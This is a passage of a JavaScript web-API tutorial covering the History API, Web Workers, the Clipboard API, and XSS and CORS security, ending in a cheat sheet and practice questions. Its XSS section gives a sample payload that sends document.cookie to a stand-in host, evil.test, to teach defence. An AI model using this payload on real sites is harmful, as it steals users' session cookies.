history.replaceState({ page: 2, filter: "new" }, "", "/products?page=2&filter=new");

console.log(history.state); // { page: 2, filter: 'new' }
```

`pushState` does **not** fire any event and does not load anything. When the user presses Back/Forward, `popstate` fires:

```js
window.addEventListener("popstate", (event) => {
  console.log("navigated to", location.pathname, event.state);
  renderRoute(location.pathname);
});
```

A tiny router:

```js
const routes = {
  "/": () => (app.textContent = "Home"),
  "/about": () => (app.textContent = "About"),
};

function navigate(path) {
  history.pushState({}, "", path);
  (routes[path] ?? (() => (app.textContent = "404")))();
}

document.addEventListener("click", (e) => {
  const a = e.target.closest("a[data-link]");
  if (!a) return;
  e.preventDefault();
  navigate(new URL(a.href).pathname);
});
window.addEventListener("popstate", () => navigate(location.pathname));
```

- The URL passed to `pushState` must be **same-origin** or a `SecurityError` is thrown.
- The server must return the app shell for deep links (`/about` on a fresh load), otherwise a refresh gives 404. This is the "history fallback" rule.
- `state` must be structured-cloneable and keep it small (browsers limit size).
- `history.scrollRestoration = "manual"` lets you control scroll position on navigation.
- The `hashchange` event and `location.hash` give a simpler (no server config) routing option.
- The newer **Navigation API** (`navigation.navigate()`, `navigation.addEventListener("navigate", ...)`) is a more complete replacement in supporting browsers.
- **View Transitions:** `document.startViewTransition(() => updateDOM())` animates between DOM states in supporting browsers.

---

## 14. Web Workers

JavaScript in the page runs on **one main thread**: heavy computation freezes the UI. A **Web Worker** runs a script on a **separate thread**. Workers cannot touch the DOM; they communicate by **messages**.

```js
// worker.js
self.addEventListener("message", (event) => {
  const n = event.data;
  let sum = 0;
  for (let i = 0; i <= n; i++) sum += i;   // heavy loop, UI stays responsive
  self.postMessage(sum);
});
```

```js
// main.js
const worker = new Worker("worker.js");

worker.addEventListener("message", (event) => {
  console.log("result:", event.data);   // result: 5000000050000000
});

worker.postMessage(100_000_000);
console.log("main thread is free");     // prints immediately
```

- Messages are **copied** with the structured clone algorithm (no functions, no DOM nodes). Large buffers can be **transferred** (zero copy, original becomes unusable):

```js
const buffer = new ArrayBuffer(1024 * 1024);
worker.postMessage(buffer, [buffer]);
console.log(buffer.byteLength); // 0  (transferred)
```

- Module workers allow `import`:

```js
const w = new Worker(new URL("./worker.js", import.meta.url), { type: "module" });
```

- Handle failures and stop workers:

```js
worker.addEventListener("error", (e) => console.error("worker error:", e.message));
worker.terminate();      // from outside
// self.close();         // from inside the worker
```

- Inside a worker you have `fetch`, timers, `IndexedDB`, `importScripts` (classic), `crypto`, but **no** `document` or `window`.

A promise wrapper for request/response style:

```js
function runInWorker(worker, data) {
  return new Promise((resolve, reject) => {
    const { port1, port2 } = new MessageChannel();
    port1.onmessage = (e) => resolve(e.data);
    worker.onerror = reject;
    worker.postMessage(data, [port2]);   // worker replies on event.ports[0]
  });
}
```

**Worker types:**

| Type | Purpose |
|------|---------|
| Dedicated Worker | one page owns it (most common) |
| Shared Worker | shared by several tabs of the same origin |
| Service Worker | network proxy for offline caching, push notifications, background sync |
| Worklets | audio, paint, animation (specialized) |

- **`SharedArrayBuffer` + `Atomics`** enable true shared memory between threads (requires cross-origin isolation headers: `Cross-Origin-Opener-Policy: same-origin` and `Cross-Origin-Embedder-Policy: require-corp`).
- **`OffscreenCanvas`** lets a worker render canvas graphics.
- Creating a worker has a startup cost; reuse a **worker pool** (`navigator.hardwareConcurrency` gives core count) rather than spawning one per task.
- Libraries such as **Comlink** turn `postMessage` into async function calls.
- Rule of thumb: move work to a worker when a task regularly takes longer than roughly 50 ms (a "long task").

A minimal service worker cache (cache-first):

```js
// sw.js
self.addEventListener("install", (e) => {
  e.waitUntil(caches.open("v1").then((c) => c.addAll(["/", "/app.js", "/style.css"])));
});
self.addEventListener("fetch", (e) => {
  e.respondWith(caches.match(e.request).then((hit) => hit ?? fetch(e.request)));
});
// register: navigator.serviceWorker.register("/sw.js");  (HTTPS or localhost only)
```

---

## 15. Clipboard API

The asynchronous Clipboard API reads and writes the system clipboard. It works only in a **secure context** (HTTPS or localhost) and generally needs a **user gesture** (such as a click).

```js
const copyBtn = document.querySelector("#copy");

copyBtn.addEventListener("click", async () => {
  try {
    await navigator.clipboard.writeText("Copied from JS!");
    console.log("copied");
  } catch (err) {
    console.error("copy failed:", err.name);   // NotAllowedError, etc.
  }
});
```

Reading text requires **permission** (a prompt in most browsers):

```js
pasteBtn.addEventListener("click", async () => {
  try {
    const text = await navigator.clipboard.readText();
    console.log("clipboard:", text);
  } catch (err) {
    console.error("paste blocked:", err.name);
  }
});
```

Copy the text of an element and give feedback:

```js
async function copyElementText(el, button) {
  await navigator.clipboard.writeText(el.textContent.trim());
  const old = button.textContent;
  button.textContent = "Copied!";
  setTimeout(() => (button.textContent = old), 1500);
}
```

Listening to clipboard events (these also work for the user's own copy and paste):

```js
document.addEventListener("copy", (e) => {
  e.clipboardData.setData("text/plain", "Custom copied text");
  e.preventDefault();
});
document.addEventListener("paste", (e) => {
  const text = e.clipboardData.getData("text/plain");
  console.log("pasted:", text);
});
```

- Rich data uses `navigator.clipboard.write([new ClipboardItem({ "text/html": blob, "text/plain": blob2 })])`, and images can be copied via `image/png` blobs.

```js
async function copyRich(html, plain) {
  const item = new ClipboardItem({
    "text/html": new Blob([html], { type: "text/html" }),
    "text/plain": new Blob([plain], { type: "text/plain" }),
  });
  await navigator.clipboard.write([item]);
}
```

- Fallback for old browsers or insecure contexts (deprecated): create a hidden `<textarea>`, `select()` it, then `document.execCommand("copy")`.
- Treat pasted content as **untrusted input**: never insert pasted HTML with `innerHTML` without sanitizing.
- Feature detect: `if (navigator.clipboard?.writeText) { ... }`.
- Permissions API: `navigator.permissions.query({ name: "clipboard-read" })` (support varies by browser).
- Related share and file APIs: `navigator.share()` (mobile share sheet), File System Access API, Drag and Drop `DataTransfer`.

---

## 16. Security: XSS, textContent vs innerHTML, CORS

**Cross-Site Scripting (XSS)** happens when an attacker's text is interpreted as HTML or JavaScript in another user's browser. The attacker can then steal data, act as the user, or deface the page.

```js
// DANGEROUS: user input placed in innerHTML
const comment = '<img src=x onerror="fetch(\'https://evil.test/?c=\'+document.cookie)">';
document.querySelector("#out").innerHTML = comment;   // script runs!

// SAFE: treat as text
document.querySelector("#out").textContent = comment; // displayed literally
```

First rule: **use `textContent` (or `createTextNode`, or `setAttribute` for plain values) for any data you did not write yourself.**

Dangerous sinks to avoid with untrusted data:

| Sink | Why |
|------|-----|
| `innerHTML`, `outerHTML`, `insertAdjacentHTML` | parses HTML |
| `document.write` | parses HTML |
| `eval`, `new Function`, `setTimeout("string")` | executes code |
| `el.setAttribute("onclick", ...)`, `on*` attributes | executes code |
| `a.href = userInput`, `location = userInput` | `javascript:` URLs |
| `script.src`, `iframe.srcdoc` | loads code |

Types of XSS: **stored** (saved in the database, shown to others), **reflected** (echoed from the URL/query), **DOM-based** (client-side code writes untrusted data into a sink, for example from `location.hash`).

```js
// DOM-based XSS example
// https://site.test/#<img src=x onerror=alert(1)>
// document.body.innerHTML = location.hash.slice(1);   // vulnerable
document.body.textContent = decodeURIComponent(location.hash.slice(1)); // safe
```

Escape helper (when you must build an HTML string):

```js
const escapeHTML = (s) =>
  String(s).replace(/[&<>"']/g, (c) => ({
    "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;",
  }[c]));

console.log(escapeHTML('<b onclick="x()">hi</b>'));
// &lt;b onclick=&quot;x()&quot;&gt;hi&lt;/b&gt;
```

**Defense in depth against XSS**

1. **Output encoding / safe APIs** (`textContent`) by default.
2. **Sanitize** necessary HTML with DOMPurify (or the browser Sanitizer API / `setHTML` where available):

```js
// import DOMPurify from "dompurify";
// el.innerHTML = DOMPurify.sanitize(untrustedHtml);
```

3. **Content Security Policy (CSP)** header limits where scripts can load from and blocks inline script:

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none'; base-uri 'self'
```

4. **Trusted Types** (`require-trusted-types-for 'script'`) forces dangerous sinks to receive vetted values.
5. `HttpOnly` cookies so injected script cannot read session cookies.
6. Add `rel="noopener noreferrer"` on `target="_blank"` links to untrusted sites.

**Same-Origin Policy and CORS**

The **origin** is scheme + host + port. By default scripts on `https://a.com` cannot read responses from `https://b.com`. **CORS** (Cross-Origin Resource Sharing) is how a **server** opts in to sharing its responses with other origins using HTTP headers.

```
Response from api.example.com:
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST, PUT
Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Allow-Credentials: true
```

- **Simple requests** (GET/POST with basic headers) are sent directly; the browser checks the response headers and blocks JS from reading the result when they do not match.
- **Preflighted requests** (custom headers like `Authorization`, `Content-Type: application/json`, methods like PUT/DELETE) first send an `OPTIONS` request; the server must answer with the allowed methods/headers.
- With `credentials: "include"` the server must send an explicit origin (not `*`) and `Allow-Credentials: true`.
- CORS is enforced **by the browser** to protect users. It is **not** server authentication, and tools like curl ignore it. Fix CORS errors on the server, not in the front end (`mode: "no-cors"` only gives an unreadable opaque response).
- Related: **CSRF** (cross-site request forgery) is mitigated by `SameSite` cookies and CSRF tokens; **clickjacking** by `frame-ancestors` CSP or `X-Frame-Options`.
- `postMessage` between windows: always check `event.origin` and pass a specific target origin, never `"*"` with sensitive data.

```js
window.addEventListener("message", (e) => {
  if (e.origin !== "https://trusted.example.com") return;
  console.log("safe message:", e.data);
});
```

---

## Quick Cheat Sheet

| Task | Code |
|------|------|
| Select one / many | `document.querySelector(sel)` / `querySelectorAll(sel)` |
| Safe text | `el.textContent = value` |
| Create + add | `const e = document.createElement("li"); parent.append(e)` |
| Remove | `el.remove()` |
| Replace children | `parent.replaceChildren(...nodes)` |
| Classes | `el.classList.add/remove/toggle/contains` |
| Data attributes | `el.dataset.userId` |
| Listener | `el.addEventListener("click", fn, { once, passive, signal })` |
| Delegation | `parent.addEventListener("click", e => e.target.closest(".x"))` |
| Stop default | `e.preventDefault()` |
| Stop bubbling | `e.stopPropagation()` |
| Form data | `Object.fromEntries(new FormData(form))` |
| Fetch JSON | `const r = await fetch(u); if (!r.ok) throw ...; await r.json()` |
| Cancel fetch | `AbortController` / `AbortSignal.timeout(ms)` |
| Local storage | `localStorage.setItem(k, JSON.stringify(v))` |
| Build URL | `new URL(path, base)`, `url.searchParams.set(k, v)` |
| Visible in viewport | `new IntersectionObserver(cb).observe(el)` |
| Watch DOM changes | `new MutationObserver(cb).observe(el, opts)` |
| Animations | `requestAnimationFrame(frame)` |
| SPA navigation | `history.pushState(state, "", url)` + `popstate` |
| Background thread | `new Worker("w.js")`, `postMessage`, `onmessage` |
| Copy text | `await navigator.clipboard.writeText(text)` |
| XSS rule | untrusted data goes to `textContent`, never `innerHTML` |
| CORS | server sends `Access-Control-Allow-Origin`; browser enforces |

Event phases: **capture (down) then target then bubble (up)**.

Storage choice: small settings, `localStorage`; per-tab temporary, `sessionStorage`; auth, `HttpOnly` cookie; large data, IndexedDB.

---

## Practice Questions

**1. What is the difference between `querySelectorAll` and `getElementsByClassName`?**

<details><summary>Answer</summary>

`querySelectorAll` takes any CSS selector and returns a static `NodeList` snapshot with `forEach`. `getElementsByClassName` takes class names only and returns a **live** `HTMLCollection` that updates when the DOM changes (no `forEach`; convert with `Array.from`).
</details>

**2. Why is `el.innerHTML = userComment` risky, and what is the safe alternative?**

<details><summary>Answer</summary>

It parses the string as HTML, so a comment like `<img src=x onerror=...>` executes script (XSS). Use `el.textContent = userComment`, or sanitize with DOMPurify if HTML is genuinely required.
</details>

**3. In what order do these log when the button is clicked? The parent has a normal listener and a capture listener.**

```js
parent.addEventListener("click", () => console.log("parent bubble"));
parent.addEventListener("click", () => console.log("parent capture"), true);
child.addEventListener("click", () => console.log("child"));
```

<details><summary>Answer</summary>

`parent capture`, `child`, `parent bubble`. Capturing goes top-down first, then the target, then bubbling back up.
</details>

**4. Implement delegation so clicks on any `<li>` inside `#list` (including later-added ones) log its text.**

<details><summary>Answer</summary>

```js
list.addEventListener("click", (e) => {
  const li = e.target.closest("li");
  if (li && list.contains(li)) console.log(li.textContent);
});
```
</details>

**5. What is the difference between `preventDefault()` and `stopPropagation()`?**

<details><summary>Answer</summary>

`preventDefault()` cancels the browser's default action (navigation, form submit) but the event still bubbles. `stopPropagation()` stops the event from reaching other elements' listeners but does not cancel the default action.
</details>

**6. Does `fetch("/missing")` reject for a 404? How do you handle it correctly?**

<details><summary>Answer</summary>

No. `fetch` resolves for any HTTP response and rejects only on network errors (or abort). Check `if (!res.ok) throw new Error(res.status)` before parsing.
</details>

**7. What does this store, and what does `getItem` return afterwards?**

```js
localStorage.setItem("user", { name: "A" });
console.log(localStorage.getItem("user"));
```

<details><summary>Answer</summary>

It stores the string `"[object Object]"` because storage converts values to strings. Use `JSON.stringify` on write and `JSON.parse` on read.
</details>

**8. When would you choose `IntersectionObserver` over a `scroll` listener, and `requestAnimationFrame` over `setInterval`?**

<details><summary>Answer</summary>

`IntersectionObserver` is asynchronous and optimized by the browser, so it avoids running code on every scroll event and forced layout reads; ideal for lazy loading and infinite scroll. `requestAnimationFrame` syncs with the display refresh and pauses in hidden tabs, giving smoother, cheaper animations than `setInterval`.
</details>

**9. After `history.pushState({}, "", "/a")`, does the page load `/a` or fire `popstate`?**

<details><summary>Answer</summary>

Neither. `pushState` only changes the URL and history entry. `popstate` fires only when the user navigates (Back/Forward or `history.go`). Your code must render the new view itself.
</details>

**10. A front-end call to another origin fails with a CORS error. Where is it fixed and why does `curl` still work?**

<details><summary>Answer</summary>

On the **server**, by returning proper `Access-Control-Allow-*` headers (and handling `OPTIONS` preflights). CORS is a browser-enforced protection for users; `curl` is not a browser and does not enforce the Same-Origin Policy.
</details>
